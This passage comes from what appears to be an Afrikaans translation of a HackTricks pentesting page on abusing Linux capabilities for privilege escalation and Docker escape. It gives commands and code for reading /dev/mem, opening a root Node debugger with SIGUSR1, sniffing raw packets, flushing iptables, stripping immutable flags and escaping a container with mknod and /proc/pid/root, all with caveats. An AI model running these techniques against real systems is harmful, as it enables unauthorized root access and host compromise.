Sodra jy [SETUID-vermoë](linux-capabilities.md#cap_setuid) het, kan jy na die afdeling daarvan gaan om te sien hoe om voorregte te eskaleer.

**Voorbeeld met omgewing (Docker-ontsnapping)**

Docker se gedokumenteerde verstekstel vermoëns sluit **CAP_SETFCAP** in, maar die werklike stel hang van die looptydkonfigurasie af.<sup>[[19]](#references)</sup>
Jy kan die prosesvermoëns nagaan met:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Hierdie vermoë laat toe dat lêervermoëns geskryf word, maar verleen nie op sigself daardie vermoëns aan die huidige proses nie en omseil ook nie die reëls vir lêers, die vermoënsgrensstel en naamruimtes wat toegepas word wanneer die lêer uitgevoer word nie.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Die toegelate vermoëns van die lêer word beperk deur die proses se vermoënsgrensstel, en die effektiewe bietjie van die lêer bepaal of die lêer se toegelate stel by die proses se effektiewe stel gevoeg word. Daarom maak die toevoeging van vermoëns tot ’n lêer nie outomaties elke aangevraagde vermoë bruikbaar tydens uitvoering nie.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) bied ’n aantal sensitiewe bewerkings, waaronder toegang tot `/dev/mem`, `/dev/kmem` of `/proc/kcore`, die wysiging van `mmap_min_addr`, toegang tot stelseloproepe `ioperm(2)` en `iopl(2)`, en verskeie skyfopdragte. Die `FIBMAP ioctl(2)` word ook via hierdie vermoë geaktiveer, wat in die [verlede](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html) probleme veroorsaak het. Volgens die man-bladsy laat dit die houer ook toe om ’n reeks toestelspesifieke bewerkings op ander toestelle uit te voer.<sup>[[14]](#references)</sup>

Dit kan nuttig wees vir **voorregte-eskalasie** en ’n **Docker-ontsnapping**.<sup>[[14]](#references)</sup>

Die vermoë alleen stel nie ’n bruikbare koppelvlak bloot nie. ’n Houerontsnapping vereis ook ’n toeganklike gasheertoestel of -hulpbron, toestemming volgens die toestel-cgroup en lêerstelsel, en ’n hardeware- en kernspesifieke tegniek. Streng `/dev/mem`-beleide, kernuitsluiting, virtualisering, seccomp en LSM-beleide sluit gewoonlik die algemene weë uit. Bevestig eers die vermoë en blootstelling:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

As `/dev/mem` die goedgekeurde koppelvlak is, kan ’n weggooibare laboratoriumomgewing demonstrasies bied van geheue-openbaarmaking oor grense heen deur ’n reeks te lees en te hash wat uit daardie laboratorium se hardewarekaart gekies is:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Moenie die reeks raai nie: die lees van sekere MMIO-streke kan newe-effekte hê, en ’n geldige adres op een platform kan hardeware of kerngeheue op ’n ander platform beheer. Verandering van kerngeheue of beheer van toestelle vereis ’n goedgekeurde, platformspesifieke bewys; daar is geen veilige, universele voorbeeld van ’n rou skryfbewerking nie.

## CAP_KILL

**Hierdie vermoë omseil toestemmingskontroles vir die stuur van seine na prosesse in die gevalle wat deur die kern gedefinieer word**.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

Gestel die **`python`** -binêre lêer het hierdie vermoë. As jy **ook ’n diens- of sokketkonfigurasie kon wysig** (of enige konfigurasielêer wat met ’n diens verband hou), kon jy dit met ’n agterdeur besmet, en dan die proses wat met daardie diens verband hou, beëindig en wag totdat die nuwe konfigurasielêer met jou agterdeur uitgevoer word.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Voorregte-eskalasie met kill**

As jy kill-vermoëns het en daar ’n **node-program as root loop** (of as ’n ander gebruiker), kan jy dit waarskynlik die **sein** **SIGUSR1-sein** **stuur om die node-ontfouter oop te maak** , waaraan jy dan kan koppel.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Hierdie vermoë laat binding aan internetpoorte onder 1024 toe.** Dit verleen nie regstreeks breër voorregte-eskalasie nie.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

As **`python`** hierdie vermoë het, sal dit op enige poort kan luister en selfs van daar af aan enige ander poort kan koppel (sommige dienste vereis verbindings vanaf poorte met spesifieke voorregte).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) laat prosesse toe om **RAW- en PACKET-sokke te skep**, sodat hulle arbitrêre netwerkpakkette kan genereer en stuur. Dit kan veiligheidsrisiko’s in omgewings met houers skep, soos pakketvervalsing, verkeersinspuiting en die omseiling van netwerktoegangsbeheer. Kwaadwilliges kan dit uitbuit om houerroetering te ontwrig of die gasheernetwerk se sekuriteit in gevaar te stel, veral wanneer daar nie voldoende brandmuurbeskerming is nie. Boonop ondersteun **CAP_NET_RAW** bewerkings soos ping via RAW ICMP-versoeke.<sup>[[14]](#references)</sup>

**Dit kan pakketvaslegging met ’n geskikte sokkekoppelvlak moontlik maak.** Dit verleen nie regstreeks breër voorregte-eskalasie nie.<sup>[[14]](#references)</sup>

Vir ’n pad wat tot blootstelling van aanmeldbewyse lei, moet jy ook bevestig dat die huidige rekening ’n vasleggingsnutsding met effektiewe vermoëns kan uitvoer, dat die betrokke verkeer deur ’n koppelvlak beweeg wat in sy netwerknaamruimte sigbaar is, en dat aanmeldmateriaal in gewone teks gestuur word. HTTP Basic-aanmeldbewyse oor ongeënkripteerde HTTP kan byvoorbeeld op loopback waargeneem word as die vasleggingsnutsding toegang tot daardie koppelvlak het. ’n Rekeningoorgang vereis boonop dat die vasgelegde aanmeldbewys vir ’n ander identiteit werk; ’n lêervermoë of ’n sigbare aanmeldversoek alleen bewys nie dat ’n wagwoord hergebruik word nie.

Op ’n draadlose gasheer is ’n uitvoerbare WPS-ouditnutsding soos `reaver` met effektiewe `CAP_NET_RAW`, plus ’n AP en ’n koppelvlak in monitormodus wat deur `iw dev` sigbaar is, nog ’n leidraad vir hersiening. Dit is **nie** bewys van ’n werkbare voorregverhoging nie: die AP moet WPS-PIN-verifikasie sonder effektiewe sluiting beskikbaar stel, bereikbaar wees vanaf die draadlose koppelvlak en ’n PSK openbaar; gasheerregte verander slegs as dié PSK vir ’n rekening hergebruik word. Passiewe enumerasie behoort koppelvlakmodusse en -vermoëns aan te meld, nie peilings uit te stuur of PIN-kodes te probeer nie. Sien [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) vir die swakheid in WPS-PIN en [Reaver se projekdokumentasie](https://github.com/shift/reaver-wps) vir die nutsding se gedrag.

**Voorbeeld met ’n binêre lêer**

As die binêre lêer **`tcpdump`** hierdie vermoë het, sal jy dit kan gebruik om netwerkinligting vas te vang.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

As die **omgewing** hierdie vermoë toeken, kan **`tcpdump`** dit ook gebruik om verkeer te snuffel.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer 2**

Die volgende voorbeeld is **`python2`** -kode wat nuttig kan wees om verkeer op die koppelvlak "**lo**" (**plaaslike gasheer**) te onderskep. Die kode kom uit die laboratorium "_Die grondbeginsels: CAP-NET_BIND + NET_RAW_" van [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) gee die houer die vermoë om **netwerkkonfigurasies te wysig**, insluitend firewallinstellings, roetetabelle, soktoestemmings en netwerkkoppelvlakinstellings in die huidige netwerknaamruimte. Dit kan ook promiskue modus op ’n koppelvlak in daardie naamruimte aktiveer; dit kan verkeer blootstel wat by daardie koppelvlak afgelewer word, maar dit laat nie op sigself toe dat willekeurige koppelvlakke in ander netwerknaamruimtes gesnuffel word nie.<sup>[[14]](#references)</sup>

Hierdie bewerkings raak die proses se **huidige netwerknaamruimte**. Beheer oor die gasheer se netwerktoestand vereis `--network=host`, Kubernetes `hostNetwork: true`, of ’n afsonderlike primitief om ’n naamruimte binne te gaan. `CAP_NET_RAW` alleen bied nie ’n algemene gasheerdop nie, maar dit het deel gevorm van ’n gedokumenteerde, protokolspesifieke ontsnapping: ’n historiese GCE-ketting het worteltoegang, die gasheer se netwerknaamruimte, `CAP_NET_ADMIN`, `CAP_NET_RAW`, metadataverkeer in leesbare teks en ’n versoek aan die gasheeragent wat vatbaar is vir ’n wedloop gekombineer om ’n SSH-sleutel in te voeg. Sien [GCP - Ontsnapping uit Network Docker](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) vir die volledige voorvereistes en voorbehoude oor moderne HTTPS-metadata.

**Voorbeeld met ’n binêre lêer**

Kom ons veronderstel dat die **python-binêre lêer** hierdie vermoëns het.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Hierdie vermoë laat toe dat inode-vlae soos onveranderlik en slegs-byvoeging gewysig word.** Dit verleen nie direk breër voorregverhoging nie.<sup>[[14]](#references)</sup>

**Voorbeeld met ’n binêre lêer**

As jy vind dat ’n lêer onveranderlik is en python hierdie vermoë het, kan jy **die onveranderlike kenmerk verwyder en die lêer wysigbaar maak:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Die bewerkings `FS_IOC_GETFLAGS` en `FS_IOC_SETFLAGS` lees en werk inode-vlae by; `FS_IMMUTABLE_FL` is die onveranderlike vlag wat deur hierdie voorbeeld verwyder word.<sup>[[27]](#references)</sup>

> [!TIP]
> Let daarop dat hierdie onveranderlike kenmerk gewoonlik soos volg gestel en verwyder word:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) maak die uitvoering van die `chroot(2)`-stelseloproep moontlik, wat ontsnapping uit ’n swak saamgestelde `chroot(2)`-hok deur middel van bekende tegnieke kan toelaat.<sup>[[11]](#references)[[14]](#references)</sup>

Dit is ’n **vermoë om uit ’n chroot-hok te ontsnap, nie ’n selfstandige ontsnapping van ’n houer na die gasheer nie**. Dit stel nie die gasheerlêerstelsel bloot nie en omseil ook nie die toestemmings daarvan nie. As ’n gasheerwortel reeds gemonteer is of via `/proc/<pid>/root` bereikbaar is, maak `chroot()` daardie bestaande boom bloot die proses se padnaamwortel. Om monteringsnaamruimtes afsonderlik met `setns(2)` te verander, vereis beide `CAP_SYS_CHROOT` en `CAP_SYS_ADMIN` in die oproeper se gebruikersnaamruimte, plus `CAP_SYS_ADMIN` in die gebruikersnaamruimte wat die teikenmonteringsnaamruimte besit.<sup>[[14]](#references)</sup>

- [Hoe om uit verskillende chroot-oplossings te ontsnap](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: chroot-ontsnappingsnutsding](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) maak die uitvoering van die `reboot(2)`-stelseloproep vir stelselherbegins moontlik, insluitend opdragte soos `LINUX_REBOOT_CMD_RESTART2`; dit maak ook `kexec_load(2)` moontlik, en vanaf Linux 3.17 ook `kexec_file_load(2)`, om onderskeidelik nuwe of ondertekende kernels vir ineenstortings te laai.<sup>[[14]](#references)</sup>

Binne ’n private PID-naamruimte beëindig ’n ondersteunde `reboot()`-versoek daardie naamruimte se init-proses, eerder as om die gasheer te herbegin. Die herbegin van die gasheer vereis dus die aanvanklike PID-naamruimte, gewoonlik deur PID-deling met die gasheer. ’n Kexec-gebaseerde oorname vereis boonop ’n versoenbare beeld, ’n beskikbare stelseloproep en ’n permissiewe beleid vir sluiting en handtekeninge. Moenie een van hierdie bewerkings op ’n gedeelde gasheer uitvoer bloot om die vermoë te toets nie:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) is in Linux 2.6.37 van die breër **CAP_SYS_ADMIN** afgeskei, spesifiek om die vermoë te verleen om die `syslog(2)`-oproep te gebruik. Hierdie vermoë maak dit moontlik om kernadresse via `/proc` en soortgelyke koppelvlakke te sien wanneer die instelling `kptr_restrict` op 1 staan; hierdie instelling beheer die blootstelling van kernadresse. Sedert Linux 2.6.39 is die verstekwaarde vir `kptr_restrict` 0, wat beteken dat kernadresse blootgestel word, hoewel baie verspreidings dit om veiligheidsredes op 1 stel (verberg adresse behalwe vir uid 0) of op 2 (verberg adresse altyd).<sup>[[14]](#references)</sup>

Daarbenewens laat **CAP_SYSLOG** toegang tot `dmesg`-afvoer toe wanneer `dmesg_restrict` op 1 gestel is. Ondanks hierdie veranderinge behou **CAP_SYS_ADMIN** die vermoë om `syslog`-bewerkings uit te voer, weens historiese presedente.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) brei die funksionaliteit van die `mknod`-stelseloproep uit verby die skep van gewone lêers, FIFO’s (genoemde pype) of UNIX-domeinsokke. Dit maak spesifiek die skep van spesiale lêers moontlik, insluitend:<sup>[[14]](#references)</sup>

- **S_IFCHR**: Karakterspesiale lêers, dit wil sê toestelle soos terminale.
- **S_IFBLK**: Blokspesiale lêers, dit wil sê toestelle soos skywe.

Hierdie vermoë is nuttig vir prosesse wat toestellêers moet skep, insluitend karakter- of bloktoestelle.<sup>[[14]](#references)</sup>

Dit is ingesluit in Docker se gedokumenteerde verstekstel vermoëns; verifieer die werklike looptydopstelling eerder as om aan te neem dat elke ontplooiing dieselfde verstekwaardes gebruik ([Moby se versteklys van vermoëns](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Vir ’n ontsnapping uit ’n houer kan `CAP_MKNOD` ’n ontbrekende verwysing na ’n werklike gasheertoestel skep, maar dit **skep nie** die onderliggende toestel nie en **omseil nie** die toestel-cgroup nie. Die volledige ketting vereis:

1. Doeltreffende `CAP_MKNOD` in die aanvanklike gebruikersnaamruimte, omdat toestelskepping nie naamruimte-beperk is nie.
2. Die korrekte blok- of karaktertoesteltipe en hoof-/kleinnommers vir ’n werklike gasheertoestel.
3. Toestel-cgroup-toestemming om daardie toestel oop te maak.
4. ’n Versoenbare lêerstelselbewuste leser, of `CAP_SYS_ADMIN` om ’n bloklêerstelsel te mount.
5. Lêerstelsel- en LSM-toestemming om die nodus te skep en te gebruik.

Vir ’n ext-familie-laboratoriumbloktoestel waarvan die werklike hoof-/kleinnommers `252:1` is, is ’n leesalleen-validering:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Vervang die nommers met dié wat deur `/sys/class/block/<device>/dev` gerapporteer word. As die skep van die nodus slaag, maar die oopmaak daarvan `Operation not permitted` oplewer, blokkeer die toestel-cgroup steeds toegang. Dit is die normale resultaat in ’n houer wat bloot Docker se verstek-`CAP_MKNOD` het, sonder ’n uitdruklike toestelmagtiging.

Daar is ook ’n afsonderlike **plaaslike voorregverhogingstegniek met twee vastrapplekke** wat nie met direkte toegang tot houertoestelle verwar moet word nie. ’n Wortelproses in ’n houer wat die aanvanklike gebruikersnaamruimte deel, kan ’n bloktoestelnodus skep, terwyl ’n onbevoorregte dop op die gasheer met ’n ooreenstemmende UID daardie nodus deur `/proc/<container-pid>/root` oopmaak. Die oopmaakaksie word dan in die cgroup van die gasheerdop geëvalueer, sodat die houer se toestel-cgroup-weiering nie meer die toestel beskerm nie.<sup>[[7]](#references)</sup>

Skep die nodus binne die houer en hou ’n proses aan die gang as die UID van die bestaande gasheervastrapplek:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Identifiseer vanuit die bestaande gasheerdop met daardie UID die gasheer-PID van die sluimerende houerproses en gebruik sy procfs-wortel as die pad na die toestel:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Hierdie ketting vereis albei vastrapplekke, ’n identiteittoegewysde of gedeelde gebruikersnaamruimte, toestemming om deur die teikengids `/proc/<pid>/root` te beweeg, ’n werklike toestel met die korrekte hoof-/kleinnommers, en ’n buitenste cgroup wat die oopmaakaksie toelaat. `hidepid`, ptrace-toegangsreëls, ’n LSM, lêerstelselonversoenbaarheid of hertoewysing van die gebruikersnaamruimte kan dit laat misluk. Die historiese tegniek is juis waardevol omdat dit verduidelik hoe `/proc/<pid>/root` die beperking op toestelle-cgroups van die *houer* kan omseil; dit beweer nie dat `CAP_MKNOD` alleen uit ’n normaal geïsoleerde houer kan ontsnap nie.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Op huidige Linux-kernele met lêervermoëns laat **`CAP_SETPCAP`** ’n draad toe om vermoëns uit sy begrensingstel by sy oorerwingstel te voeg, vermoëns uit sy begrensingstel te verwyder en sy securebits te verander. Dit laat ’n proses nie toe om willekeurig vermoëns aan ’n ander proses toe te ken nie; daardie gedrag geld slegs vir kernele voor 2.6.25 sonder ondersteuning vir lêervermoëns.<sup>[[14]](#references)</sup>

Die stelseloproep `capset()` kan ’n draad se eie effektiewe, toegelate en oorerwende stelle aanpas, maar die nuwe toegelate stel kan nie vermoëns bevat wat buite die bestaande toegelate stel val nie, en wysigings aan die oorerwingstel bly onderhewig aan kernbeperkings.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [AttackDefense (Pentester Academy) - Linux-vermoëns se voorregverhogingslaboratoriums](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Linux-voorregverhoging](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Linux-houergrondbeginsels: vermoëns](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Linux-vermoëns 101](https://linux-audit.com/linux-capabilities-101/)
- [5] [Benutting van Linux-vermoëns](https://www.linuxjournal.com/article/5737)
- [6] [Oormatige vermoëns](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Misbruik van toegang tot koppelpuntnaamruimtes via /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Linux-vermoëns: waarom hulle bestaan en hoe hulle werk](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Verstaan vermoëns in Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC om seccomp te omseil as ptrace toegelaat word](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Hoe om uit verskeie chroot-oplossings te ontsnap](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - oorspronklike CAP_DAC_READ_SEARCH Docker-ontsnappingsuitbuiting deur Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - Ubuntu-handleidingbladsy](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Houerbedrywighede - Docker-dokumentasie](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - Linux-handleidingbladsy](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
